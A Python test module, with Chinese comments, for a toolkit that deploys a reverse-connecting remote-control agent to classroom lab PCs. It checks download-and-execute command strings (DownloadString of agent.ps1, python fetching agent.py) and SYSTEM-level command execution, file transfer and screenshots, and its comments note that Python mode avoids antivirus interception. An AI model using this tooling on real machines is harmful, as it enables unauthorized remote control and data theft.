# -*- coding: utf-8 -*-
"""SYSTEM Agent：反连通道、投放会话、Python 模式、文件操作、多目标与图标管线。

从 tests/smoke.py 拆出（1.28.2）：原文件 5027 行塞了 109 个用例，改一处断言
要翻半屏。按主题分开之后单文件只装一个领域的用例，跳转与 review 都变短。
"""
from __future__ import annotations

from __future__ import annotations
import ast
import os
import socket
import subprocess
import sys
import threading
import time

from cases._shared import *  # noqa: F401,F403

def test_agent_channel():
    """Agent 通道（脚本/端口/协议）：用假 Agent 覆盖目录、传输、执行与心跳。"""
    import socket
    import tempfile
    sys.path.insert(0, os.path.join(ROOT, "tests"))
    from fixtures.fake_agent import FakeAgent
    from oseasy_toolkit.features import agent as A

    # 脚本与命令
    script = A.build_agent_script("10.0.0.1", 4444).decode("utf-8")
    for token in ("STAT", "GETB", "PUTB", "EXEC", "PING", "BYE"):
        assert token in script, token
    assert "10.0.0.1" in script and "4444" in script
    cmd3 = A.build_agent_cmd3("10.0.0.1", 8080)
    assert "http://10.0.0.1:8080/agent.ps1" in cmd3, cmd3

    # 端口挑选：三个端口互不相同且都能 bind
    ports = A.pick_ports(18080, 18444)
    assert len(set(ports.values())) == 2, ports
    for port in ports.values():
        s = socket.socket()
        try:
            s.bind(("0.0.0.0", port))
        finally:
            s.close()

    # 远端路径工具
    assert A.remote_join(r"C:\a", "b.txt") == r"C:\a\b.txt"
    assert A.remote_join(r"C:\a", r"D:\x") == r"D:\x"
    assert A.remote_parent(r"C:\a\b") == r"C:\a"
    assert A.remote_parent("C:\\") == "C:\\"
    assert A.split_path(r"C:\Windows\notepad.exe") == (r"C:\Windows", "notepad.exe")

    root = tempfile.mkdtemp()
    with open(os.path.join(root, "hello.txt"), "wb") as fh:
        fh.write(b"x" * 70000)
    os.makedirs(os.path.join(root, "sub"))

    listener = A.AgentListener("127.0.0.1", 0, accept_timeout=5).start()
    fake = FakeAgent(root).connect("127.0.0.1", listener.port)
    try:
        assert listener.wait(5), "假 Agent 未连入"
        agent = listener.agent
        assert agent.ping(), "PING 失败"
        assert agent.info()[0].startswith("lab"), agent.info()
        assert agent.pwd().startswith("C:"), agent.pwd()
        assert agent.drives() == ["C:\\"], agent.drives()

        st = agent.stat(r"C:\hello.txt")
        assert st["size"] == 70000 and not st["dir"], st
        assert agent.stat(r"C:\sub")["dir"] is True

        names = [e["name"] for e in agent.ls("C:\\")]
        assert names == ["sub", "hello.txt"], names

        # 下载（size=None 时自动 stat）
        local = os.path.join(tempfile.mkdtemp(), "dl.txt")
        got = agent.download(r"C:\hello.txt", local)
        assert got == 70000, got
        assert open(local, "rb").read() == b"x" * 70000

        # 上传
        up = os.path.join(root, "up.bin")
        with open(up, "wb") as fh:
            fh.write(b"y" * 9000)
        assert agent.put_file(up, r"C:\sub\up.bin") == 9000
        assert os.path.getsize(os.path.join(root, "sub", "up.bin")) == 9000

        assert "student" in agent.exec_cmd("whoami")
        assert len(agent.shot()) > 50
        assert agent.op("MKDIR", r"C:\newdir") == "OK"
        assert os.path.isdir(os.path.join(root, "newdir"))
        assert agent.op("RM", r"C:\newdir") == "OK"
        assert not os.path.exists(os.path.join(root, "newdir"))
        agent.bye()
        agent.close()
    finally:
        listener.stop()
        fake.stop()

def test_agent_session():
    """AgentSession：端口自动挑选、服务就绪、可重复停止且不泄漏端口。"""
    import socket
    from oseasy_toolkit.features import agent as A

    logs = []
    sess = A.AgentSession(bind="127.0.0.1", accept_timeout=5,
                          on_log=lambda t, tag="info": logs.append(t))
    ports = sess.start("127.0.0.1")
    try:
        assert sess.http_port == ports["http"] > 0, ports
        assert sess.rev_port == ports["rev"] > 0, ports
        # 回传端口是幽灵端口（无生产者），已从 AgentSession 删除；键位保留为 0
        assert "exfil" not in ports, ports   # 1.29.0：幽灵端口已删除
        assert len({ports["http"], ports["rev"]}) == 2, ports
        assert logs and "服务就绪" in logs[-1], logs
        # 脚本服务真的可访问
        import urllib.request
        body = urllib.request.urlopen(
            "http://127.0.0.1:%d/agent.ps1" % sess.http_port, timeout=5).read()
        assert b"STAT" in body, body[:80]
        sess.stop()
        sess.stop()          # 幂等
        # 端口已释放：再连应被拒绝
        for port in (ports["http"], ports["rev"]):
            s = socket.socket()
            s.settimeout(1.0)
            try:
                s.connect(("127.0.0.1", port))
                raise AssertionError("端口 %d 仍在监听" % port)
            except (ConnectionRefusedError, socket.timeout, OSError):
                pass
            finally:
                s.close()
    finally:
        sess.stop()

def test_agent_multi_target():
    """多目标并存：两套独立服务 / 两条独立连接 / 停一个不影响另一个。

    1.28.0 的核心承诺。以前投放第二个目标必须先把第一个断掉，因为
    AgentListener 只 accept 一次就退出线程、脚本 HTTP 服务与 agent 引用都挂在
    同一个面板上。现在每个目标各有一套，本用例把这条约束钉住。
    """
    import socket
    import tempfile
    import urllib.request
    sys.path.insert(0, os.path.join(ROOT, "tests"))
    from fixtures.fake_agent import FakeAgent
    from oseasy_toolkit.features import agent as A

    root1 = tempfile.mkdtemp()
    root2 = tempfile.mkdtemp()
    for root, name in ((root1, "one.txt"), (root2, "two.txt")):
        with open(os.path.join(root, name), "wb") as fh:
            fh.write(b"z" * 1024)

    logs = {1: [], 2: []}
    s1 = A.AgentSession(bind="127.0.0.1", accept_timeout=5,
                        on_log=lambda t, tag="info": logs[1].append(t))
    s2 = A.AgentSession(bind="127.0.0.1", accept_timeout=5,
                        on_log=lambda t, tag="info": logs[2].append(t))
    fake1 = fake2 = None
    try:
        p1 = s1.start("127.0.0.1")
        p2 = s2.start("127.0.0.1")
        # 两套服务必须落在完全不同的端口：一个端口只能有一个监听者
        assert not ({p1["http"], p1["rev"]} & {p2["http"], p2["rev"]}), (p1, p2)
        # 每个目标都有自己的脚本分发服务，两份都要能取到脚本
        for sess in (s1, s2):
            body = urllib.request.urlopen(
                "http://127.0.0.1:%d/agent.ps1" % sess.http_port, timeout=5).read()
            assert b"STAT" in body, body[:60]
        # 两台「目标机」各自回连到自己的监听端口
        fake1 = FakeAgent(root1).connect("127.0.0.1", s1.rev_port)
        assert s1.wait(5), "第一台未连入"
        fake2 = FakeAgent(root2).connect("127.0.0.1", s2.rev_port)
        assert s2.wait(5), "第二台未连入"
        # 两条连接彼此独立：不是同一个对象，各自看到自己的目录
        assert s1.agent is not None and s2.agent is not None
        assert s1.agent is not s2.agent
        assert s1.agent.ping() and s2.agent.ping()
        names1 = [e["name"] for e in s1.agent.ls("C:\\")]
        names2 = [e["name"] for e in s2.agent.ls("C:\\")]
        assert names1 == ["one.txt"], names1
        assert names2 == ["two.txt"], names2
        # 关掉第一个：第二个必须仍然在线、仍然能执行命令
        s1.stop()
        assert s2.agent.ping(3.0), "停掉一个目标后另一个掉了"
        assert "student" in s2.agent.exec_cmd("whoami")
        assert s2.state == A.SESSION_ONLINE, s2.state
        # 端口回收只发生在被停的那个目标上
        s = socket.socket()
        s.settimeout(1.0)
        try:
            s.connect(("127.0.0.1", p1["rev"]))
            raise AssertionError("第一个目标的反连端口 %d 仍在监听" % p1["rev"])
        except (ConnectionRefusedError, socket.timeout, OSError):
            pass
        finally:
            s.close()
    finally:
        s1.stop()
        s2.stop()
        for one in (fake1, fake2):
            if one is not None:
                one.stop()

def test_agent_panel_split():
    """Agent 页按职责拆分：外壳只装配，配置/列表/门面/探测各归一处，转发不缺。

    1.28.1 之前 tab.py 有 764 行、一个类扛六件事（建栏/存偏好/管列表/编排投放/
    做 PY 探测/当门面）。这里把拆分结果钉住：外壳一旦再长回去就会红。
    """
    base = os.path.join(ROOT, "oseasy_toolkit", "app", "gui", "pages",
                        "mmpc9030", "agent")

    def text_of(name):
        with open(os.path.join(base, name), "r", encoding="utf-8") as fh:
            return fh.read()

    tab = text_of("tab.py")
    n = len(tab.splitlines())
    assert n <= 420, "tab.py 又长回 %d 行：装配之外的东西请放回各自模块" % n
    # 外壳不该再自己建列表、存偏好、实例化探测器
    for token in ("Treeview(", "prefs.save", "PyProbe(bind"):
        assert token not in tab, "tab.py 里不该出现 %r（职责已拆走）" % token
    # 拆分后的宿主各自到位
    assert "prefs.save" in text_of("deployform.py"), "偏好应由 DeployForm 负责"
    assert "Treeview(" in text_of("targetlist.py"), "目标列表应自成组件"
    assert "ProbeMixin" in tab and "CurrentTargetFacade" in tab, "两个 mixin 应被混入"
    assert len(text_of("probeui.py").splitlines()) <= 140, "探测层不该再膨胀"

    # 门面与配置的转发一个都不能少（外壳 / 回归测试 / 截图脚本按这些名字取控件）
    from oseasy_toolkit.app.gui.pages.mmpc9030.agent.tab import AgentPanel
    names = ("_pages", "agent_nb", "cmd_page", "files_page", "log_page",
             "lbl_pages", "split", "prog", "lbl_xfer", "_xfer_hide_id",
             "page_tabs", "overview_page",
             "agent", "session", "tree_targets", "btn_all_bye",
             "btn_close_target", "adv", "chk_adv", "v_adv", "lbl_summary",
             "v_auto_port", "v_http", "v_rev", "v_wait", "e_http", "e_rev",
             "e_wait", "v_mode", "cb_mode", "v_interp", "cb_interp",
             "v_py_exe", "e_py_exe", "btn_probe", "v_ps_fallback",
             "chk_ps_fallback", "lbl_exe_hint")
    for name in names:
        assert hasattr(AgentPanel, name), "AgentPanel 少了转发：%s" % name
    methods = ("_new_page", "_close_current", "_current_page", "xfer_start",
               "ensure_page",
               "xfer_done", "progress", "_toggle_adv", "_mode_changed", "_mode",
               "_py_exe", "_toggle_ports", "probe_python", "deploy",
               "cancel_deploy", "disconnect", "disconnect_all", "close_current",
               "_new_target", "_select_target", "_agent_ready", "shutdown")
    for name in methods:
        assert callable(getattr(AgentPanel, name)), "AgentPanel 少了方法：%s" % name

def test_agent_python_mode():
    """Python 版 Agent：脚本可执行、cmd3 塞得进 9030 单包、真跑一遍协议。"""
    import json as _json
    import subprocess as _sp
    import tempfile as _tmp
    from oseasy_toolkit.features import agent as A
    from oseasy_toolkit.features.agent import templates_py as AP

    src = AP.build_py_script("127.0.0.1", 4444)
    ast.parse(src.decode("utf-8"), feature_version=(3, 8))
    text = src.decode("utf-8")
    assert AP.SRV_TOKEN not in text and AP.PORT_TOKEN not in text, "参数未注入"

    # auto 链：py -3 排第一（py 启动器只会拉起 Python 3；PATH 里的 python
    # 可能是指向 Python 2 的老安装或 Store 别名），后面依次 python3 / python。
    cmd3 = AP.build_py_cmd3("10.13.0.200", 8080)
    payload = _json.dumps({"type": "killallproc", "cmd1": "", "cmd3": cmd3},
                          separators=(",", ":"), ensure_ascii=False)
    assert len(payload.encode("utf-8")) <= 1023, len(payload)
    assert cmd3.startswith('py -3 -c "'), cmd3[:40]
    assert "python3" in cmd3 and "|| python -c" in cmd3, cmd3
    assert "/agent.py" in cmd3 and "powershell" not in cmd3
    # 给了 ps_path 才追加 PowerShell 兜底，且整条链仍塞得进 9030 单包
    fb = AP.build_py_cmd3("10.13.0.200", 8080, ps_path="/agent.ps1")
    assert fb.count("DownloadString") == 1 and "/agent.ps1" in fb, fb
    assert "|| %SystemRoot%" in fb and "powershell.exe" in fb, fb
    fb_payload = _json.dumps({"type": "killallproc", "cmd1": "", "cmd3": fb},
                             separators=(",", ":"), ensure_ascii=False)
    assert len(fb_payload.encode("utf-8")) <= 1023, len(fb_payload)
    one = AP.build_py_cmd3("10.13.0.200", 8080, interp="py -3")
    assert one.startswith('py -3 -c "') and "||" not in one

    # 绝对路径模式：SYSTEM 的 PATH 里常有不到 python（机房 python 多装在某个
    # 用户的 LocalAppData 下），此时必须用带引号的绝对路径，命令里不能再出现裸
    # 的 python/py 名字。
    exe = r"C:\Users\jszx\AppData\Local\Programs\Python\Python39\python.exe"
    by_exe = AP.build_py_cmd3("10.13.0.200", 8080, "python", "/agent.py", exe=exe)
    assert by_exe.startswith('"%s" -c "' % exe), by_exe[:60]
    assert "py -3" not in by_exe and " python " not in by_exe, by_exe
    assert "/agent.py" in by_exe
    # 已经带引号的路径不会被包成两层引号
    quoted = AP.build_py_cmd3("10.13.0.200", 8080, "python", "/agent.py",
                              exe='"%s"' % exe)
    assert quoted == by_exe, quoted[:60]
    # 显式路径 + PS 兜底也塞得进 9030 单包
    both = AP.build_py_cmd3("10.13.0.200", 8080, "python", "/agent.py",
                            ps_path="/agent.ps1", exe=exe)
    assert "DownloadString" in both
    _p = _json.dumps({"type": "killallproc", "cmd1": "", "cmd3": both},
                     separators=(",", ":"))
    assert len(_p.encode("utf-8")) <= 1023, len(_p)

    # 诊断能力已迁到 features/agent/probe.py（结果自动回传，见后面的测试）

    # 服务端确实按 /agent.py 提供脚本
    sess = A.AgentSession(bind="127.0.0.1", accept_timeout=8, mode="python")
    ports = sess.start("127.0.0.1")
    try:
        import urllib.request
        body = urllib.request.urlopen(
            "http://127.0.0.1:%d%s" % (sess.http_port, sess.script_path), timeout=5).read()
        assert sess.script_path == "/agent.py", sess.script_path
        assert b"def main()" in body, body[:80]
        cmd = sess.cmd3("127.0.0.1")
        assert "/agent.py" in cmd, cmd
        # 默认不带 PowerShell 兜底（避免把杀软拦截点请回来），但脚本仍挂着
        assert "powershell" not in cmd, cmd
        # Python 模式也必须能取到 PS 脚本，否则兜底命令只会拿到 404
        ps = urllib.request.urlopen(
            "http://127.0.0.1:%d/agent.ps1" % sess.http_port, timeout=5).read()
        assert b"$ErrorActionPreference" in ps and b"def main()" not in ps, ps[:60]
    finally:
        sess.stop()

    # 真跑：把脚本写盘，用当前解释器启动，让它回连
    root = _tmp.mkdtemp()
    with open(os.path.join(root, "data.bin"), "wb") as fh:
        fh.write(b"z" * 40000)
    os.makedirs(os.path.join(root, "sub"))
    script_path = os.path.join(_tmp.mkdtemp(), "oe_agent.py")
    with open(script_path, "wb") as fh:
        fh.write(AP.build_py_script("127.0.0.1", 0))  # 占位，随后重写
    listener = A.AgentListener("127.0.0.1", 0, accept_timeout=10).start()
    with open(script_path, "wb") as fh:
        fh.write(AP.build_py_script("127.0.0.1", listener.port))
    proc = _sp.Popen([sys.executable, script_path])
    try:
        assert listener.wait(10), "Python Agent 未回连: %s" % listener.error
        agent = listener.agent
        assert agent.ping()
        assert agent.pwd()
        st = agent.stat(os.path.join(root, "data.bin"))
        assert st["size"] == 40000, st
        names = [e["name"] for e in agent.ls(root)]
        assert names == ["sub", "data.bin"], names
        local = os.path.join(_tmp.mkdtemp(), "d.bin")
        assert agent.download(os.path.join(root, "data.bin"), local) == 40000
        up = os.path.join(_tmp.mkdtemp(), "u.bin")
        with open(up, "wb") as fh:
            fh.write(b"q" * 3000)
        assert agent.put_file(up, os.path.join(root, "sub", "u.bin")) == 3000
        assert agent.exec_cmd("echo python-agent").strip() == "python-agent"
        assert agent.op("MKDIR", os.path.join(root, "d1")) == "OK"
        assert agent.op("RM", os.path.join(root, "d1")) == "OK"
        agent.bye()
        agent.close()
        for _ in range(50):
            if proc.poll() is not None:
                break
            time.sleep(0.05)
        assert proc.poll() == 0, proc.poll()
    finally:
        listener.stop()
        if proc.poll() is None:
            proc.kill()

def test_agent_script_routes():
    """脚本分发要能同时给 /agent.py 与 /agent.ps1，并把下载记进日志。"""
    import urllib.error
    import urllib.request
    from oseasy_toolkit.features.agent.script_server import ScriptServer

    logs = []
    srv = ScriptServer("127.0.0.1", 0, b"PY-BODY", "/agent.py",
                       extra_paths={"/agent.ps1": b"PS-BODY"},
                       on_log=lambda t, tag="info": logs.append((tag, t))).start()
    try:
        base = "http://127.0.0.1:%d" % srv.port
        assert urllib.request.urlopen(base + "/agent.py", timeout=5).read() == b"PY-BODY"
        assert urllib.request.urlopen(base + "/agent.ps1", timeout=5).read() == b"PS-BODY"
        try:
            urllib.request.urlopen(base + "/nope", timeout=5)
        except urllib.error.HTTPError as exc:
            assert exc.code == 404, exc.code
        else:
            raise AssertionError("未知路径没有返回 404")
        # 日志由 HTTP 处理线程写，客户端拿满 Content-Length 就返回了，
        # 可能在处理线程追加日志之前 —— 轮询等待，别把竞态当产品缺陷。
        def _wait_log(*needles, timeout=3.0):
            deadline = time.time() + timeout
            while time.time() < deadline:
                blob = " | ".join(t for _tag, t in logs)
                if all(n in blob for n in needles):
                    return blob
                time.sleep(0.02)
            raise AssertionError("%r 未出现在日志里：%r" % (needles, logs))

        _wait_log("/agent.py", "/agent.ps1")
        _wait_log("404")
    finally:
        srv.stop()

def test_py_probe_roundtrip():
    """诊断报告必须自动回传本机，并在本机判读出结论。

    闭环：本机起脚本服务 + 收集端口 → 目标端取脚本 → POST base64 报告
    → 本机收到原文 → interpret() 判读。旧实现把结果写在目标机 txt 里，
    机房里没人会去逐台翻文件，那不算可用。
    """
    import base64
    import json as _json
    import urllib.error
    import urllib.request
    from oseasy_toolkit.features.agent import probe as PR

    script = PR.build_probe_script("http://10.13.0.57:9000" + PR.REPORT_PATH)
    assert PR.REPORT_PATH.encode() in script
    assert b"UploadString" in script and b"WHERE_PYTHON" in script, script[:200]
    cmd3 = PR.build_probe_cmd3("10.13.0.57", 8080)
    assert PR.PROBE_SCRIPT_PATH in cmd3, cmd3
    payload = _json.dumps({"type": "killallproc", "cmd1": "", "cmd3": cmd3},
                          separators=(",", ":"))
    assert len(payload.encode("utf-8")) <= 1023, len(payload)

    probe = PR.PyProbe(bind="127.0.0.1", timeout=8.0)
    try:
        ports = probe.start("127.0.0.1")
        body = urllib.request.urlopen(
            "http://127.0.0.1:%d%s" % (ports["http"], PR.PROBE_SCRIPT_PATH),
            timeout=5).read()
        assert b"UploadString" in body, body[:120]
        report = "\r\n".join([
            "WHOAMI=nt authority\\system",
            "IS64PROC=True",
            "PF=C:\\Program Files",
            "PF64=C:\\Program Files",
            "WHERE_PYTHON=",
            "PY_V=",
            "ENV_PATH=C:\\Windows\\system32",
            "REG_PATH=C:\\Windows\\system32;C:\\Program Files\\Python39",
            "DIR_PF64=Python39",
            "REG_INSTALL=3.9=C:\\Program Files\\Python39",
        ])
        data = base64.b64encode(report.encode("utf-8"))
        req = urllib.request.Request(
            "http://127.0.0.1:%d%s" % (ports["report"], PR.REPORT_PATH),
            data=data, method="POST")
        assert urllib.request.urlopen(req, timeout=5).read() == b"OK"
        assert probe.wait(5), "本机没有收到回传"
        assert "REG_PATH" in probe.report, probe.report[:120]
        codes = [f["code"] for f in PR.interpret(probe.report)]
        assert "stale_path" in codes, codes
    finally:
        probe.stop()

    probe2 = PR.PyProbe(bind="127.0.0.1", timeout=1.0)
    try:
        ports = probe2.start("127.0.0.1")
        big = base64.b64encode(b"X" * (PR.MAX_REPORT_BYTES + 100))
        try:
            urllib.request.urlopen(
                "http://127.0.0.1:%d%s" % (ports["report"], PR.REPORT_PATH),
                data=big, timeout=5)
        except urllib.error.HTTPError as exc:
            assert exc.code == 400, exc.code
        assert probe2.report is None, "超长回传应被丢弃"
    finally:
        probe2.stop()

def test_probe_interpret():
    """判读表：七种情形都要认得（纯函数，喂合成报告）。"""
    from oseasy_toolkit.features.agent.probe import interpret

    base = {
        "WHOAMI": "nt authority\\system", "IS64PROC": "True",
        "PF": "C:\\Program Files", "PF64": "C:\\Program Files",
        "WHERE_PYTHON": "", "PY_V": "",
        "ENV_PATH": "C:\\Windows\\system32",
        "REG_PATH": "C:\\Windows\\system32",
        "DIR_PF64": "", "DIR_C": "", "REG_INSTALL": "",
    }
    pydir = "C:\\Program Files\\Python39"

    def rep(**kw):
        d = dict(base)
        d.update(kw)
        return "\r\n".join("%s=%s" % (k, v) for k, v in d.items())

    cases = [
        ("stale_path", rep(REG_PATH="C:\\Windows\\system32;" + pydir,
                           DIR_PF64="Python39", REG_INSTALL="3.9=" + pydir)),
        ("wow64", rep(IS64PROC="False", PF="C:\\Program Files (x86)",
                      PF64="C:\\Program Files", DIR_PF64="Python39")),
        ("store", rep(WHERE_PYTHON="C:\\Users\\a\\AppData\\Local\\Microsoft"
                                  "\\WindowsApps\\python.exe")),
        ("user_path", rep(WHERE_PYTHON="C:\\Users\\x\\AppData\\Local\\Programs"
                                     "\\Python\\Python39\\python.exe")),
        ("blocked", rep(WHERE_PYTHON=pydir + "\\python.exe",
                        PY_V="Access is denied.")),
        ("ok", rep(WHERE_PYTHON=pydir + "\\python.exe", PY_V="Python 3.9.13")),
        ("not_installed", rep()),
    ]
    for want, text in cases:
        codes = [f["code"] for f in interpret(text)]
        assert want in codes, (want, codes)
    assert interpret("")[0]["code"] == "empty"

def test_prefs_and_pysession():
    """界面偏好往返 + AgentSession 把 python 绝对路径带进 cmd3。"""
    import stat as _stat
    import tempfile as _tmp
    from oseasy_toolkit.features.preferences import settings as prefs
    from oseasy_toolkit.features import agent as A

    old_dir = os.environ.get("OSEASY_CACHE_DIR")
    root = _tmp.mkdtemp()
    os.environ["OSEASY_CACHE_DIR"] = root
    try:
        assert prefs.load() == {}, prefs.load()
        assert prefs.put("py_exe", r"C:\Python39\python.exe") is True
        assert prefs.get("py_exe") == r"C:\Python39\python.exe", prefs.get("py_exe")
        assert prefs.get("missing", "dflt") == "dflt"
        # 显式要求回退时才拼 PowerShell
        sess2 = A.AgentSession(bind="127.0.0.1", accept_timeout=5,
                               mode="python", py_exe=r"C:\Python39\python.exe",
                               ps_fallback=True)
        sess2.start("127.0.0.1")
        try:
            assert "DownloadString" in sess2.cmd3("127.0.0.1")
        finally:
            sess2.stop()

        # 文件坏掉时静默降级，不抛
        with open(prefs.pref_path(), "w", encoding="utf-8") as fh:
            fh.write("{not json")
        assert prefs.load() == {}, prefs.load()
        assert prefs.put("py_exe", "x") is True

        sess = A.AgentSession(bind="127.0.0.1", accept_timeout=5,
                              mode="python", interp="auto",
                              py_exe=r"C:\Python39\python.exe")
        ports = sess.start("127.0.0.1")
        try:
            cmd = sess.cmd3("127.0.0.1")
            assert cmd.startswith('"C:\\Python39\\python.exe" -c "'), cmd[:60]
            # 默认不引入 powershell：用户换 Python 模式往往正是为了躲开
            # SysWOW64\WindowsPowerShell 的杀软拦截
            assert "DownloadString" not in cmd and "powershell" not in cmd, cmd
            # 反连端口注入在脚本体里（命令里只有脚本 HTTP 端口），不能丢
            import urllib.request
            body = urllib.request.urlopen(
                "http://127.0.0.1:%d/agent.py" % ports["http"], timeout=5).read()
            assert ("PORT = %d" % ports["rev"]).encode() in body, body[:200]
        finally:
            sess.stop()
    finally:
        if old_dir is None:
            os.environ.pop("OSEASY_CACHE_DIR", None)
        else:
            os.environ["OSEASY_CACHE_DIR"] = old_dir

def test_agent_ready_after_wait():
    """wait() 返回 True 时 session.agent 必须已经可用。

    真实炸过：listener 先 set(_accepted) 再回调 on_agent，于是 CLI 等到 True 后
    立刻读 sess.agent 得到 None，崩在 `NoneType has no attribute greeting`。
    GitHub Actions 的真实 Windows runner 上复现，本地因为是回环、时序凑巧没暴露。
    """
    import socket as _socket
    from oseasy_toolkit.features.agent import AgentSession

    sess = AgentSession(bind="127.0.0.1", accept_timeout=5,
                        on_log=lambda *a, **k: None)
    ports = sess.start("127.0.0.1")
    conn = None
    try:
        conn = _socket.create_connection(("127.0.0.1", ports["rev"]), timeout=5)
        conn.sendall(b"HELLO 1|2|host\n")
        assert sess.wait(5), "没等到反连"
        assert sess.agent is not None, "wait() 返回后 agent 仍为 None（时序竞态回归）"
        assert "HELLO" in (sess.agent.greeting or ""), sess.agent.greeting
    finally:
        if conn is not None:
            try:
                conn.close()
            except OSError:
                pass
        sess.stop()


def test_agent_shot_hardening():
    """抓屏在三种现场都要给人话（1.28.6）。

    老版本只有一句 `shot failed: <原文>`，现场分不清是缺依赖、会话 0，还是桌面被锁。
    Python 版更糟：会话 0 里 `BitBlt` 不报错，只回一张全黑图，看起来像「截到了」。
    """
    import ast
    from oseasy_toolkit.features.agent import templates as PS
    from oseasy_toolkit.features.agent import templates_py as AP

    ps = PS.AGENT_PS
    assert "会话 0" in ps and "交互桌面" in ps, "PowerShell 版缺会话 0 的判定"
    assert "Windows Desktop Runtime" in ps, "PowerShell 版缺「缺依赖」的提示"
    assert ps.count("{") == ps.count("}"), "PowerShell 模板花括号不配对"
    assert "CopyFromScreen" in ps and "VirtualScreen" in ps

    py = AP.build_py_script("127.0.0.1", 4444).decode("utf-8")
    ast.parse(py, feature_version=(3, 8))
    for token in ("ProcessIdToSessionId", "会话 0", "SM_XVIRTUALSCREEN",
                  "BitBlt 失败", "GetDIBits 失败"):
        assert token in py, "Python 版抓屏缺少 %r" % token
    # 多显示器要用虚拟桌面尺寸（76~79），只取主屏会切掉负坐标那一块
    assert "GetSystemMetrics(78)" in py and "GetSystemMetrics(79)" in py
    # 句柄不能按 c_int 收：GetDC/SelectObject 必须声明原型
    assert "user32.GetDC.restype" in py and "gdi32.SelectObject.argtypes" in py

    from oseasy_toolkit.app.gui.pages.mmpc9030.agent.shotview import scale_factor
    assert scale_factor(1920, 1080) == 4
    assert scale_factor(300, 200) == 1
    assert scale_factor(481, 200) == 2
    assert scale_factor(0, 0) == 1

def test_agent_tabbar_ui():
    """工作区页签：自绘页签条 + 固定概览页（1.28.3）。

    两条界面要求：
      1. 不再有独立的「新建终端 / 新建文件窗格」按钮，改成页签栏末尾的 ＋
         下拉菜单；每个页签文字右边自带 ✕；
      2. 默认不打开终端，第一页是「信息概览」，连上目标后显示设备信息，
         并且它固定在最前、不可关闭。
    这里钉住结构（运行行为在 tests/gui/agent_connect.py 与 agent_files.py 里跑）。
    """
    base = os.path.join(ROOT, "oseasy_toolkit", "app", "gui", "pages",
                        "mmpc9030", "agent")

    def text_of(name):
        with open(os.path.join(base, name), "r", encoding="utf-8") as fh:
            return fh.read()

    view = text_of("targetview.py")
    assert "ttk.Notebook(" not in view, "页签容器不该再用 ttk.Notebook"
    assert "PageTabs(" in view and "OverviewPage(" in view
    assert "menu_items=MENU_NEW" in view, "页签条菜单项应由页面通过 menu_items 注入"
    assert '新建终端' in view and '新建文件窗格' in view, "页面专属菜单不应留在主题控件里"
    assert "tab_tools" not in view, "顶部不该再有一行新建/关闭按钮"
    assert 'self._new_page("cmd")' not in view, "默认不该替用户打开终端"
    assert "closable=False" in view, "概览页必须标成不可关闭"
    assert len(view.splitlines()) <= 760, len(view.splitlines())

    theme = os.path.join(ROOT, "oseasy_toolkit", "app", "gui", "theme")
    with open(os.path.join(theme, "tabs.py"), "r", encoding="utf-8") as fh:
        tabs = fh.read()
    assert "class PageTabs" in tabs
    for token in ("CLOSE_TEXT", "PLUS_TEXT", "menu_labels"):
        assert token in tabs, "页签条缺少 %r" % token
    assert "MENU_NEW" not in tabs and "新建终端" not in tabs, \
        "PageTabs 应保持通用，不绑定具体页面菜单"
    assert len(tabs.splitlines()) <= 340, len(tabs.splitlines())

    over = text_of("overview.py")
    assert "class OverviewPage" in over and "ShotView(" in over
    for token in ("INFO", "pwd", "set_online", "set_offline", "refresh"):
        assert token in over, "概览页缺少 %r" % token
    # 1.46.8：本次连接移到设备信息下方，右侧整块留给桌面预览
    assert "self.box_link.grid(row=1" in over and "self.shot.grid(row=0, column=1" in over
    assert len(over.splitlines()) <= 340, len(over.splitlines())

    # 桌面预览自成组件：定时器、抓取、保存都在这一个文件里（1.28.5 拆分）
    shot = text_of("shotview.py")
    assert "class ShotView" in shot
    for token in ("LIVE_KEY", "def grab", "def save", "_tick", "interval_seconds",
                  "自动截图", "保存一张截图", "桌面预览"):
        assert token in shot, "桌面预览组件缺少 %r" % token
    assert "正在抓屏" not in shot, "不再显示截图获取中的文案"
    assert "btn_shot" not in shot, "抓屏按钮应移除，只保留保存一张截图"
    assert "lbl_info" not in shot, "截图状态文案应移除（会让预览区抖动）"
    assert "_preview_holder.pack_propagate(False)" in shot, "预览容器应禁止子控件撑开"
    assert len(shot.splitlines()) <= 320, len(shot.splitlines())

    # 菜单与接口：＋ 下必须是这两项；页签条要对得起 Notebook 那套叫法
    from oseasy_toolkit.app.gui.pages.mmpc9030.agent.targetview import MENU_NEW
    from oseasy_toolkit.app.gui.theme.tabs import PageTabs
    assert [label for _kind, label in MENU_NEW] == ["新建终端", "新建文件窗格"]
    for name in ("add", "forget", "select", "tabs", "tab", "index", "page_of"):
        assert callable(getattr(PageTabs, name)), "PageTabs 少了方法：%s" % name
    assert callable(getattr(PageTabs, "menu_labels")), "页签条少了 menu_labels"
